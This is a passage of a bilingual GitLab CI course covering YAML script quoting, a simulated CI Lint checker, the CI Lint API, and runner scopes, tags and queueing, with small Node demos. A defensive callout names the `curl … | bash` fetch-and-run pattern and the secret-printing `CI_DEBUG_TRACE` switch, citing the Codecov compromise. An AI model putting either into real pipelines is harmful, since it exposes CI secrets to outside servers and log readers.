y['vi-du'].script.forEach((muc, i) =&gt; {
  const kieu = typeof muc === 'string' ? 'chuỗi' : 'ĐỐI TƯỢNG';
  console.log(&#96;&#36;{i + 1}. &#36;{kieu.padEnd(9)} &#36;{JSON.stringify(muc)}&#96;);
});

try {
  yaml.load('test:&#92;n  script: [npm test]&#92;ntest:&#92;n  script: [echo hai]&#92;n');
} catch (e) {
  console.log(&#96;hai job trùng tên "test": js-yaml báo &#36;{e.reason}&#96;);
}</code></pre>
<div class="out">1. ĐỐI TƯỢNG {"echo &#92;"Status":"ok&#92;""}
2. ĐỐI TƯỢNG {"echo Status":"ok"}
3. chuỗi     "echo &#92;"Status: ok&#92;""
4. chuỗi     "echo xong"
5. chuỗi     "echo &#92;"dong 1&#92;"&#92;necho &#92;"dong 2&#92;"&#92;n"
6. chuỗi     "echo &#92;"mot cau viet thanh hai dong&#92;"&#92;n"
hai job trùng tên "test": js-yaml báo duplicated mapping key</div>
<p>Dòng 1 và 2 không còn là lệnh mà thành đối tượng. Dấu nháy kép nằm <em>giữa</em> dòng không cứu được, vì YAML chỉ coi là chuỗi có nháy khi nháy đứng <em>đầu</em>. Cách đúng là bọc cả lệnh trong nháy đơn (dòng 3). Dòng 4 mất phần sau dấu <code>#</code>. Ký hiệu <code>|</code> giữ từng dòng thành từng lệnh, còn <code>&gt;</code> gộp các dòng thành một. Dòng cuối là js-yaml từ chối khoá trùng; GitLab đọc YAML bằng trình khác và, như đã nêu ở trên, tài liệu chỉ nói khó đoán job nào được giữ. Đừng trông vào việc bị báo lỗi.</p>

<h3>CI Lint và pipeline editor: soát trước khi tốn một lượt chạy</h3>
<p>Có ba lớp kiểm, lớp sau bắt được thứ lớp trước bỏ lọt:</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Cú pháp YAML</div><div class="lz-nsub">Thụt lề, ngoặc, nháy. Trình đọc YAML nào cũng làm được.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Luật của GitLab (CI Lint)</div><div class="lz-nsub">Khoá đúng tên, đúng kiểu, stage tồn tại, needs trỏ job có thật, tệp include gộp được.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Chạy thật trên runner</div><div class="lz-nsub">Ảnh có tồn tại không, lệnh có trong ảnh không, có runner khớp tag không, test có đạt không.</div></div></div>
</div>
<p>Để thấy khoảng cách giữa lớp 1 và lớp 2, đây là tệp sai cố ý <code>sai.gitlab-ci.yml</code>:</p>
<pre><code class="language-yaml">image: node:22

stages: [test, deploy]

test:
  stage: test
  scripts:
    - npm test

build:
  stage: build
  script:
    - echo build

smoke:
  stage: test
  script:
    - echo Status: ok

deploy:
  stage: deploy
  needs: [Test]
  script:
    - echo deploy</code></pre>
<p>js-yaml đọc nó ngon lành. Chương trình <code>05-soat.mjs</code> bắt chước vài phép soát của lớp 2 (lời báo là của bài, không phải của GitLab):</p>
<pre><code class="language-javascript">// MÔ PHỎNG vài phép soát NGỮ NGHĨA mà "YAML đọc được" không bắt. Lời báo là của bài,
// không phải của GitLab. Muốn kết luận thật thì dùng CI Lint.
// Dùng: node 05-soat.mjs &lt;tệp .gitlab-ci.yml&gt;
import fs from 'node:fs';
import yaml from 'js-yaml';

const tep = process.argv[2] ?? 'sai.gitlab-ci.yml';
const y = yaml.load(fs.readFileSync(tep, 'utf8'));
console.log('MÔ PHỎNG (không phải CI Lint thật) — quy tắc theo docs.gitlab.com/ci/yaml');
console.log(&#96;tệp: &#36;{tep}&#96;);
console.log(&#96;js-yaml đọc được, khoá cấp ngoài: &#36;{Object.keys(y).join(', ')}&#96;);

const toanCuc = ['stages', 'default', 'variables', 'include', 'workflow'];
const cuCapNgoai = ['image', 'services', 'cache', 'before_script', 'after_script'];
const stages = ['.pre', ...(y.stages ?? ['build', 'test', 'deploy']), '.post'];
const jobs = Object.entries(y)
  .filter(([t]) =&gt; !toanCuc.includes(t) &amp;&amp; !cuCapNgoai.includes(t) &amp;&amp; !t.startsWith('.'));
const tenJob = jobs.map(([t]) =&gt; t);
const loi = [];

for (const k of cuCapNgoai) if (k in y) loi.push(&#96;cảnh báo: "&#36;{k}" ở cấp ngoài đã bị đánh dấu lỗi thời, đưa vào default&#96;);
for (const [ten, j] of jobs) {
  if (!j.script &amp;&amp; !j.trigger &amp;&amp; !j.extends) loi.push(&#96;&#36;{ten}: thiếu script (hoặc trigger)&#96;);
  if (!stages.includes(j.stage ?? 'test')) loi.push(&#96;&#36;{ten}: stage "&#36;{j.stage}" không có trong stages&#96;);
  for (const dong of [j.script ?? []].flat(2)) {
    if (typeof dong !== 'string') loi.push(&#96;&#36;{ten}: một dòng script không phải chuỗi: &#36;{JSON.stringify(dong)}&#96;);
  }
  for (const n of j.needs ?? []) {
    const can = typeof n === 'string' ? n : n.job;
    if (!tenJob.includes(can)) loi.push(&#96;&#36;{ten}: needs "&#36;{can}" nhưng không có job tên đó&#96;);
  }
}
console.log(loi.length ? loi.map((l) =&gt; &#96;- &#36;{l}&#96;).join('&#92;n') : '- không thấy lỗi trong các phép soát này');</code></pre>
<pre><code class="language-bash">node 05-soat.mjs sai.gitlab-ci.yml
node 05-soat.mjs .gitlab-ci.yml</code></pre>
<div class="out">MÔ PHỎNG (không phải CI Lint thật) — quy tắc theo docs.gitlab.com/ci/yaml
tệp: sai.gitlab-ci.yml
js-yaml đọc được, khoá cấp ngoài: image, stages, test, build, smoke, deploy
- cảnh báo: "image" ở cấp ngoài đã bị đánh dấu lỗi thời, đưa vào default
- test: thiếu script (hoặc trigger)
- build: stage "build" không có trong stages
- smoke: một dòng script không phải chuỗi: {"echo Status":"ok"}
- deploy: needs "Test" nhưng không có job tên đó
MÔ PHỎNG (không phải CI Lint thật) — quy tắc theo docs.gitlab.com/ci/yaml
tệp: .gitlab-ci.yml
js-yaml đọc được, khoá cấp ngoài: stages, default, variables, test, smoke
- không thấy lỗi trong các phép soát này</div>
<p>Theo thứ tự, năm dòng báo là: <code>image</code> ở cấp ngoài đã lỗi thời; <code>test</code> thiếu script (vì gõ thành <code>scripts</code>); chặng <code>build</code> chưa khai trong <code>stages</code>; một dòng script không phải chuỗi; <code>needs: [Test]</code> không trỏ job nào, vì tên job phân biệt chữ hoa chữ thường.</p>

<p><strong>Pipeline editor</strong> (trình soạn pipeline trên web) mở ở <strong>Build → Pipeline editor</strong>. Nó có bốn tab:</p>
<table>
<thead><tr><th>Tab</th><th>Để làm gì</th></tr></thead>
<tbody>
<tr><td><strong>Edit</strong></td><td>Sửa tệp, cú pháp được soát liên tục khi gõ.</td></tr>
<tr><td><strong>Visualize</strong></td><td>Hình các stage, job và đường <code>needs</code>.</td></tr>
<tr><td><strong>Validate</strong></td><td>Chọn nguồn chạy rồi bấm kiểm: mô phỏng việc tạo pipeline. Ở đây cũng có mục CI Lint để dán một đoạn cấu hình.</td></tr>
<tr><td><strong>Full configuration</strong></td><td>Tệp sau khi gộp <code>include</code>, <code>extends</code>, anchor (đoạn dùng lại). Điều kiện <code>rules</code> được tính như một lần push vào nhánh mặc định.</td></tr>
</tbody>
</table>
<div class="callout warn"><p><strong>Ô commit của editor mặc định trỏ nhánh mặc định.</strong> Sửa thử trên web rồi bấm commit mà không đổi nhánh là đẩy thẳng vào <code>main</code> (nếu bạn có quyền). Đổi tên nhánh trước.</p></div>
<p>Muốn kiểm từ dòng lệnh, GitLab có API CI Lint. Token (chuỗi thông hành) được đọc vào biến, không gõ thẳng vào lệnh:</p>
<pre><code class="language-bash">read -rs GITLAB_TOKEN        <span class="tok-comment"># dán token rồi Enter, không hiện trên màn hình</span>
PROJECT_ID=12345             <span class="tok-comment"># số ID ở trang chính của project</span>
TEP=.gitlab-ci.yml           <span class="tok-comment"># tệp đem đi kiểm</span>
jq --null-input --arg yaml "$(&lt;"$TEP")" '{content: $yaml}' |
  curl -sS --request POST &#92;
    --header "PRIVATE-TOKEN: $GITLAB_TOKEN" &#92;
    --header "Content-Type: application/json" &#92;
    --data @- "https://gitlab.com/api/v4/projects/$PROJECT_ID/ci/lint" |
  jq '{valid, errors, warnings}'</code></pre>
<p>Lần đầu kiểm tệp đúng. Để kiểm tệp sai, đổi <code>TEP</code> rồi chạy lại nguyên lệnh <code>jq … | curl … | jq …</code> ở trên, vẫn đứng ở <code>jgc-lab/labflow</code>. Tệp này phải được lưu sẵn vào <code>jgc-lab/b62</code> (bước 1 phần Thực hành) và còn nguyên lỗi, tức trước bước 4:</p>
<pre><code class="language-bash">TEP=../b62/sai.gitlab-ci.yml   <span class="tok-comment"># đường dẫn tính từ jgc-lab/labflow</span>
<span class="tok-comment"># chạy lại lệnh jq … | curl … | jq … ở trên, XONG mới xoá token:</span>
unset GITLAB_TOKEN</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không gọi GitLab) — trên máy bạn, cần thấy:</strong> một đối tượng JSON có <code>valid</code> bằng <code>true</code> và <code>errors</code> rỗng cho tệp đúng; với <code>sai.gitlab-ci.yml</code> thì <code>valid</code> là <code>false</code> và <code>errors</code> có nội dung. Cần token được phép gọi API của project (thường là scope <code>api</code>; kiểm trang tài liệu). <strong>Đạt khi:</strong> hai tệp cho hai giá trị <code>valid</code> khác nhau.</p></div>
<p>Nếu đã cài <code>glab</code> (công cụ dòng lệnh của GitLab) và đăng nhập, <code>glab ci lint</code> làm việc tương tự; thêm <code>--dry-run</code> để mô phỏng việc tạo pipeline.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — "CI Lint xanh là pipeline sẽ xanh".</strong> Lint không chạy lệnh nào của bạn. Gõ sai tên ảnh, thiếu <code>curl</code>, sai tag runner, quên commit lockfile đều lọt qua lớp 2. Cách tránh: coi Lint là cửa đầu tiên, rồi vẫn đẩy lên một nhánh thử và đọc log job.</p></div>

<h3>Khi job đỏ: đọc gì, và đừng bật gì</h3>
<p>Mở log job và đi theo thứ tự: runner nào nhận, ảnh nào được kéo, lệnh cuối cùng in ra trước dòng báo lỗi, mã thoát. Cách phân loại này giống <a href="/courses/github-actions/learn?lessonSlug=ga-8-4-thu-tu-doc">đọc một lần chạy CI đỏ</a> bên GitHub. Hai khoá tiện nhưng chỉ nên nhận mặt ở đây: <code>timeout</code> (hạn giờ của job) và <code>retry</code> (chạy lại tối đa 2 lần, mặc định 0); chi tiết ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-5-services-lich">bài 7.5</a>.</p>
<div class="callout danger"><p><strong>Góc kẻ xấu: log và script tải từ mạng.</strong> Biến <code>CI_DEBUG_TRACE: "true"</code> in mọi chi tiết, kể cả nội dung <em>mọi biến và bí mật</em> mà job có; tài liệu gọi đó là rủi ro bảo mật nghiêm trọng. Đừng bật trên project nhiều người xem log. Và <code>before_script</code> kiểu <code>curl … | bash</code> là giao quyền chạy lệnh cho máy chủ người khác. Năm 2021, script Bash Uploader của Codecov bị sửa để gửi biến môi trường CI ra ngoài, khách hàng phải đổi toàn bộ bí mật. Phòng: dùng ảnh đã có sẵn công cụ, ghim phiên bản, kiểm mã băm tệp tải về.</p></div>

<h3>cuongthai.com: tệp này thay được việc gì</h3>
<div class="note-ct"><p>cuongthai.com dùng GitHub Actions chỉ để lint và typecheck, còn deploy chạy bằng script <code>deploy-nha.sh</code>. Job trong bài là cùng một loại việc: chạy lệnh kiểm trên máy sạch. Hiện không có lý do chuyển sang GitLab. Điều đáng mang theo là ý "xanh ở một lớp chưa phải xanh ở lớp sau": ngày 18/08/2026 ảnh backend build xanh, đẩy xanh, tráo xanh, rồi khởi động lại vô tận và API chết 502 khoảng bảy phút. CI Lint xanh cũng chỉ là một lớp.</p></div>
<p>Khi nào một VPS cộng script vẫn đủ: một người làm, ít lần deploy, không cần ai review lệnh build. Khi nào đáng có <code>.gitlab-ci.yml</code>: nhiều người cùng đẩy mã, cần mọi merge request được test trong cùng một môi trường, và cần lịch sử ai chạy gì.</p>

<h3>Ở công ty làm thế nào</h3>
<ul>
<li><code>.gitlab-ci.yml</code> sửa qua merge request, người review đọc cả tab Full configuration vì job thật có thể đến từ <code>include</code>.</li>
<li>Ảnh được ghim ít nhất tới dòng phiên bản, job nhạy cảm ghim digest; nhiều công ty kéo ảnh từ registry nội bộ thay vì thẳng Docker Hub.</li>
<li><code>default</code> giữ ít và rõ. Lệnh dài được đưa vào script trong repo (như <code>ci/smoke.sh</code>) để chạy được ở máy cá nhân và soát bằng shellcheck.</li>
<li>Intern thường được giao: sửa job đỏ, thêm một job lint, chuyển khoá cấp ngoài đã lỗi thời vào <code>default</code>. Việc đầu tiên: tìm xem job đỏ đang thừa hưởng gì từ <code>default</code> và <code>include</code>.</li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<p><strong>Intern/fresher — "Một job GitLab tối thiểu cần gì?"</strong> Trả lời mẫu: một tên và <code>script</code> (hoặc <code>trigger</code>); không ghi <code>stage</code> thì vào <code>test</code>; cần một runner khớp tag. <em>Hỏi tiếp:</em> "Job không khai image thì chạy trên gì?" (ảnh mặc định của runner executor docker; shell thì chạy trên máy). <em>Lỗi hay gặp:</em> bảo phải khai <code>stages</code> và <code>image</code> mới chạy được.</p>
<p><strong>Intern/fresher — "default có before_script, job cũng có, thì sao?"</strong> Trả lời mẫu: cái của job thay hẳn, không nối. <em>Hỏi tiếp:</em> "Làm sao một job không nhận gì từ default?" (<code>inherit: default: false</code>, hoặc ghi đè từng khoá). <em>Lỗi hay gặp:</em> "chạy cả hai, chung trước riêng sau".</p>
<p><strong>1–2 năm — "after_script khác script thế nào, có nên rollback trong đó không?"</strong> Trả lời mẫu: shell riêng, không thấy biến export, lỗi không đổi kết quả job, không chạy trong một số kiểu hỏng và mặc định không chạy khi quá giờ; rollback nên là bước hoặc job rõ ràng mà thất bại thì thấy được. <em>Hỏi tiếp:</em> "Vậy after_script hợp việc gì?" (dọn tạm, in thông tin gỡ lỗi). <em>Lỗi hay gặp:</em> coi nó như <code>finally</code> bảo đảm tuyệt đối.</p>
<p><strong>3 năm trở lên — "Làm sao để một thay đổi CI không làm đỏ mọi project dùng chung?"</strong> Trả lời mẫu: cấu hình chung có phiên bản và được ghim; project template tự có pipeline thử; lint và mô phỏng qua API trước khi phát hành; nâng từng project. <em>Hỏi tiếp:</em> "Lint xanh đã đủ chưa?" (chưa, phải chạy thật trên một project mẫu). <em>Lỗi hay gặp:</em> sửa thẳng nhánh mà mọi nơi đang trỏ tới.</p>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
<li>Tạo <code>jgc-lab/b62</code>, lưu <code>vi-du-default.yml</code>, <code>02-gop-default.mjs</code>, <code>sai.gitlab-ci.yml</code>, <code>05-soat.mjs</code> rồi chạy hai chương trình.</li>
<li>Xoá dòng <code>before_script: []</code> của job <code>kiem-shell</code>, chạy lại <code>02-gop-default.mjs</code>. Đoán trước nó nhận gì.</li>
<li>Đổi <code>default: [tags]</code> của job <code>thong-bao</code> thành <code>default: false</code>, chạy lại.</li>
<li>Sửa <code>sai.gitlab-ci.yml</code> tới khi <code>05-soat.mjs</code> không còn báo gì.</li>
<li>Nếu có project GitLab: dán bản đã sửa vào Validate → CI Lint và so với mô phỏng.</li>
</ol>
<p><strong>Đạt khi:</strong> bước 2 job <code>kiem-shell</code> hiện <code>before_script ["npm ci"]  (từ default)</code> (và bạn nói được vì sao job đó sẽ đỏ trên runner); bước 3 dòng <code>tags</code> của <code>thong-bao</code> thành <code>(không có)</code>; bước 4 in <code>- không thấy lỗi trong các phép soát này</code>.</p></div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">job (công việc)</span><span class="v">Đơn vị chạy trên một runner, có kết quả xanh hoặc đỏ.</span></div>
<div class="kv"><span class="k">stage (chặng)</span><span class="v">Nhóm job; mặc định chặng sau chờ mọi job chặng trước thành công.</span></div>
<div class="kv"><span class="k">image (ảnh container)</span><span class="v">Khuôn tạo môi trường cho job.</span></div>
<div class="kv"><span class="k">default (mặc định)</span><span class="v">Giá trị job nhận khi không tự khai khoá đó.</span></div>
<div class="kv"><span class="k">lockfile (tệp khoá phiên bản)</span><span class="v">package-lock.json; npm ci bắt buộc có.</span></div>
<div class="kv"><span class="k">exit code (mã thoát)</span><span class="v">0 là thành công, khác 0 là hỏng.</span></div>
<div class="kv"><span class="k">CI Lint (soát cấu hình CI)</span><span class="v">Kiểm tệp theo luật GitLab mà không chạy lệnh.</span></div>
<div class="kv"><span class="k">deprecated (lỗi thời)</span><span class="v">Còn chạy nhưng không nên dùng cho mã mới.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>Khoá cấp ngoài không phải khoá toàn cục thì là job; job thường bắt buộc có <code>script</code>.</li>
<li><code>npm ci</code> cần lockfile khớp <code>package.json</code>, và xoá <code>node_modules</code> cũ.</li>
<li><code>image</code> chọn môi trường cho executor chạy container; ghim phiên bản, đừng để <code>latest</code>.</li>
<li><code>default</code> không trộn: job khai khoá nào thì thay cả khoá đó.</li>
<li><code>before_script</code> và <code>script</code> chung shell; <code>after_script</code> tách riêng, không đổi kết quả job và không phải lúc nào cũng chạy.</li>
<li>YAML đọc được, Lint xanh, chạy thật xanh là ba chuyện khác nhau.</li>
</ul>

<a class="link-card" href="https://docs.gitlab.com/ci/yaml/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">GitLab — CI/CD YAML syntax reference</span><span class="lc-sub">Tra default, inherit, image, script, before_script, after_script.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/yaml/script/" target="_blank" rel="noopener">
  <span class="lc-ico">⌨</span>
  <span class="lc-body"><span class="lc-title">GitLab — Scripts and job logs</span><span class="lc-sub">Cách viết script, dấu nháy, lệnh nhiều dòng.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/yaml/lint/" target="_blank" rel="noopener">
  <span class="lc-ico">🔍</span>
  <span class="lc-body"><span class="lc-title">GitLab — Validate CI/CD configuration</span><span class="lc-sub">CI Lint dùng ở đâu và mô phỏng pipeline ra sao.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/pipeline_editor/" target="_blank" rel="noopener">
  <span class="lc-ico">🖊</span>
  <span class="lc-body"><span class="lc-title">GitLab — Pipeline editor</span><span class="lc-sub">Bốn tab Edit, Visualize, Validate, Full configuration.</span></span>
</a>
<a class="link-card" href="https://about.codecov.io/security-update/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡</span>
  <span class="lc-body"><span class="lc-title">Codecov — Security update 2021</span><span class="lc-sub">Vì sao script tải từ mạng trong CI là chuỗi cung ứng.</span></span>
</a>
</div>
`,
    },
    {
      title: "6.3 — Runners: shared, group, project; executors shell, docker, kubernetes|||6.3 — Runner: shared, group, project; executor shell, docker, kubernetes",
      slug: "jgc-6-3-runner",
      type: "LESSON",
      isFreePreview: true,
      description: "Runner GitLab kéo việc về thế nào, tag và phạm vi chọn máy ra sao, executor shell/docker/kubernetes khác gì, và vì sao job kẹt pending.",
      content: `${SL('jgc-06-3')}
<div class="ml-en">
<span class="eyebrow">Chapter 6 · Lesson 6.3 · GitLab Runner</span>
<h2>GitLab pushes work to no machine: runners come and ask, and the executor decides what kind of box the job runs in</h2>
<p class="lead">This lesson answers: which machine runs a job from <code>.gitlab-ci.yml</code>, who picks it, and why some jobs stay <em>pending</em> forever. You will be able to read a project's Runners page, choose the right tags, read <code>config.toml</code> and know which executor is safe for what.</p>

<p>First week of an internship: you add a job, push, and it sits in <em>pending</em> all morning. No log, no red error. Your mentor asks only: "Which runner is allowed to take that job?". This lesson lets you answer.</p>

<div class="callout ok"><p>↪ Already covered in <a href="/courses/github-actions/learn?lessonSlug=ga-13-1-runner-hoat-dong">GitHub Actions 13.1 — How a runner works</a> and <a href="/courses/github-actions/learn?lessonSlug=ga-13-3-bao-mat-self-hosted">13.3 — Self-hosted security</a>: a runner calls out to ask for work so no inbound port is needed; it runs whatever code the job gives it; a machine that survives a job lets the next job see what was left. This lesson covers only where GitLab differs: three runner scopes, tag matching, executors and <code>config.toml</code>.</p></div>

<p>You need: the lab from <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">lesson 0.1</a> (project <code>labflow</code>, a runner tagged <code>jgc-lab</code>, folder <code>jgc-lab</code> with <code>js-yaml</code> installed), and <code>default</code> and <code>image</code> from <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-2-gitlab-ci-yml">lesson 6.2</a>. Node 22 or newer. Program output in this lesson is printed in Vietnamese; the text around each block explains it.</p>

<h3>Analogy: casual workers at the job board</h3>
<p><strong>GitLab</strong> is the job board. A <strong>runner</strong> is a casual worker who walks up and asks "is there a ticket that fits my skills?". A <strong>tag</strong> is a requirement written on the ticket: "must drive a forklift". The <strong>executor</strong> is where that person works: at the shared bench of the workshop, or in a freshly cleaned private room for every ticket.</p>
<div class="kv-grid">
<div class="kv"><span class="k">GitLab Runner</span><span class="v">A program you install on a machine. It registers with GitLab and then asks for jobs.</span></div>
<div class="kv"><span class="k">Scope</span><span class="v">Which projects may use this runner.</span></div>
<div class="kv"><span class="k">Tag</span><span class="v">The job asks for it, the runner has it. Decides who may take the job.</span></div>
<div class="kv"><span class="k">Executor</span><span class="v">How the runner runs the job: shell, Docker, Kubernetes…</span></div>
</div>

<h3>The runner pulls work</h3>
<p>GitLab.com does not call into your laptop. The runner calls <strong>out</strong> (outbound: the connection starts at the runner) to GitLab, asks for work, then sends logs and the result back. So a runner behind a home router or a company firewall still works, as long as it can reach GitLab.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">a new pipeline</span><span class="lz-d">GitLab creates the jobs. A job nobody has taken is pending.</span></div>
<div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">the runner asks</span><span class="lz-d">It sends requests to GitLab periodically. check_interval sets the gap, 3 seconds by default.</span></div>
<div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">GitLab matches</span><span class="lz-d">Scope, tags, protected, paused. A fitting job is handed over.</span></div>
<div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">the executor runs it</span><span class="lz-d">Creates the environment, fetches code, runs before_script and script.</span></div>
<div class="lz-step"><span class="lz-k">Step 5</span><span class="lz-t">report back</span><span class="lz-d">The log is sent bit by bit while running; the end is success or failed.</span></div>
</div>
<p>To see the model, <code>02-keo-viec.mjs</code> starts a toy "GitLab" on <code>127.0.0.1:20420</code> and a toy "runner". Only the server opens a port. The runner only calls out, asks every 100 milliseconds (to keep the demo short), and runs commands with a real <code>sh</code>. The path <code>/xin-viec</code> ("ask for work") is my own invention, <em>not</em> a GitLab API.</p>
<pre><code class="language-javascript">// A toy "GitLab" and a toy "runner". Only the server opens a port; the runner only CALLS OUT.
import http from 'node:http';
import { spawnSync } from 'node:child_process';

console.log('MÔ PHỎNG (không phải GitLab hay GitLab Runner thật) — minh hoạ mô hình runner kéo việc');
const CONG = 20420;
const hangDoi = [];
const may = http.createServer((req, res) =&gt; {
  let than = '';
  req.on('data', (d) =&gt; { than += d; });
  req.on('end', () =&gt; {
    if (req.url === '/xin-viec') {
      const job = hangDoi.shift();
      res.writeHead(job ? 201 : 204);
      return res.end(job ? JSON.stringify(job) : undefined);
    }
    const kq = JSON.parse(than);
    console.log(&#96;  máy chủ  &lt;- &#36;{kq.ten}: &#36;{kq.trangThai}, log "&#36;{kq.log}"&#96;);
    res.end();
  });
});
await new Promise((ok) =&gt; may.listen(CONG, '127.0.0.1', ok));

const goi = (duong, du) =&gt; fetch(&#96;http://127.0.0.1:&#36;{CONG}&#36;{duong}&#96;, { method: 'POST', body: du });
const ngu = (ms) =&gt; new Promise((ok) =&gt; setTimeout(ok, ms));

try {
  setTimeout(() =&gt; hangDoi.push({ ten: 'test', lenh: 'echo hai test dat' }), 250);
  setTimeout(() =&gt; hangDoi.push({ ten: 'smoke', lenh: 'echo khong thay app; exit 7' }), 300);
  let daLam = 0;
  for (let luot = 1; daLam &lt; 2 &amp;&amp; luot &lt;= 20; luot++) {
    const res = await goi('/xin-viec');
    console.log(&#96;runner hỏi lần &#36;{luot} -&gt; &#36;{res.status === 201 ? 'có việc' : 'chưa có việc'}&#96;);
    if (res.status !== 201) { await ngu(100); continue; }
    const job = await res.json();
    const r = spawnSync('sh', ['-c', job.lenh], { encoding: 'utf8' });
    const trangThai = r.status === 0 ? 'success' : &#96;failed (mã thoát &#36;{r.status})&#96;;
    await goi('/ket-qua', JSON.stringify({ ten: job.ten, trangThai, log: r.stdout.trim() }));
    daLam++;
  }
} finally {
  may.close();
}</code></pre>
<p>Run it with <code>node 02-keo-viec.mjs</code>. Output of one run on the authoring machine (macOS arm64, Node 26.8.1); the number of empty polls depends on timing, so yours may differ:</p>
<div class="out">MÔ PHỎNG (không phải GitLab hay GitLab Runner thật) — minh hoạ mô hình runner kéo việc
runner hỏi lần 1 -&gt; chưa có việc
runner hỏi lần 2 -&gt; chưa có việc
runner hỏi lần 3 -&gt; chưa có việc
runner hỏi lần 4 -&gt; có việc
  máy chủ  &lt;- test: success, log "hai test dat"
runner hỏi lần 5 -&gt; có việc
  máy chủ  &lt;- smoke: failed (mã thoát 7), log "khong thay app"</div>
<p>Three things to read. The first three polls come back empty, which is normal. The server does not know where the runner is; it only answers when asked. And job <code>smoke</code> is red only because its command returned exit code 7.</p>
<p>Compare with Jenkins from <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-2-controller-agent">lesson 1.2</a>: the Jenkins controller holds the queue and <em>assigns</em> builds to an agent's executors (even when the agent opened the connection). In GitLab, think the other way round: a runner asks only when it has room.</p>

<h3>Three scopes: instance, group, project</h3>
<p>What people call a "shared runner" is an <strong>instance runner</strong> (a runner for the whole GitLab installation). On GitLab.com these include the machines GitLab operates.</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">instance (shared)</span><span class="lz-v">Every project on that GitLab. Created by an administrator.</span></div>
<div class="lz-layer"><span class="lz-k">group</span><span class="lz-v">Every project in the group and its subgroups. Creating one needs the group Owner role.</span></div>
<div class="lz-layer"><span class="lz-k">project</span><span class="lz-v">Only the attached project. Creating one needs the Maintainer role (Settings → CI/CD → Runners).</span></div>
</div>
<p>The lower the layer, the fewer people can touch the machine. A machine holding deploy keys belongs in the narrowest one. A project runner can also be enabled for another project, unless you tick "Lock to current projects".</p>
<div class="callout warn"><p><strong>An instance runner existing does not mean your project uses it.</strong> Each project turns them on or off: Settings → CI/CD → Runners, the switch <strong>"Turn on instance runners for this project"</strong>. The lab in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">lesson 0.1</a> told you to turn it <em>off</em>, and runner <code>jgc-lab-mac</code> (tag <code>jgc-lab</code>) does not have Run untagged jobs ticked. So in a <code>labflow</code> project set up exactly as in the lab, an untagged job such as <code>lint</code> stays pending: no shared runner steps in.</p></div>
<p>When many jobs wait, the sharing order differs. Per the docs, instance runners use a <strong>fair usage</strong> queue: the project with the fewest jobs already running on instance runners goes first. Group and project runners use <strong>FIFO</strong> (first in, first out). In <code>04-hang-doi.mjs</code> project A pushes 5 jobs first, then B and C push 1 each:</p>
<pre><code class="language-javascript">// Same 7 jobs, 2 slots: instance runner (fair usage) and project/group runner (FIFO).
console.log('MÔ PHỎNG (không phải bộ lập lịch GitLab) — quy tắc theo docs.gitlab.com/ci/runners/runners_scope');
console.log('giả định: 2 chỗ chạy, job nào cũng dài 1 nhịp, hoà thì job vào hàng trước đi trước');

const hang = ['A1', 'A2', 'A3', 'A4', 'A5', 'B1', 'C1'];
const duAn = (job) =&gt; job[0];

function xep(kieu) {
  const cho = [...hang];
  let nhip = 0;
  console.log(&#96;== &#36;{kieu}&#96;);
  while (cho.length) {
    const dangChay = [];
    while (dangChay.length &lt; 2 &amp;&amp; cho.length) {
      let i = 0;
      if (kieu === 'fair usage') {
        const dem = (job) =&gt; dangChay.filter((d) =&gt; duAn(d) === duAn(job)).length;
        for (let k = 1; k &lt; cho.length; k++) if (dem(cho[k]) &lt; dem(cho[i])) i = k;
      }
      dangChay.push(...cho.splice(i, 1));
    }
    console.log(&#96;nhịp &#36;{++nhip}: &#36;{dangChay.join(' ')}&#96;);
  }
}

xep('fair usage');
xep('FIFO');</code></pre>
<div class="out">MÔ PHỎNG (không phải bộ lập lịch GitLab) — quy tắc theo docs.gitlab.com/ci/runners/runners_scope
giả định: 2 chỗ chạy, job nào cũng dài 1 nhịp, hoà thì job vào hàng trước đi trước
== fair usage
nhịp 1: A1 B1
nhịp 2: A2 C1
nhịp 3: A3 A4
nhịp 4: A5
== FIFO
nhịp 1: A1 A2
nhịp 2: A3 A4
nhịp 3: A5 B1
nhịp 4: C1</div>
<p>With fair usage, B and C do not stand behind all five of A's jobs. With FIFO, C waits until the last tick ("nhịp"). <em>What if</em> the whole company shares one group runner and one team pushes 40 jobs at once (for example with <code>parallel:matrix</code>, where one job multiplies into many variants)? Everyone else waits. That is why big teams often have their own runners. This simulation keeps only the two queueing rules: it assumes all jobs take the same time and that ties go to whoever queued first.</p>

<h3>Tags choose the runner: it needs ALL of them</h3>
<p>The documented rule: a runner is selected only if it has <strong>all</strong> the tags the job declares. Extra tags on the runner do no harm. A job with no tags runs only on a runner with <strong>Run untagged jobs</strong> ticked. Two more gates:</p>
<ul>
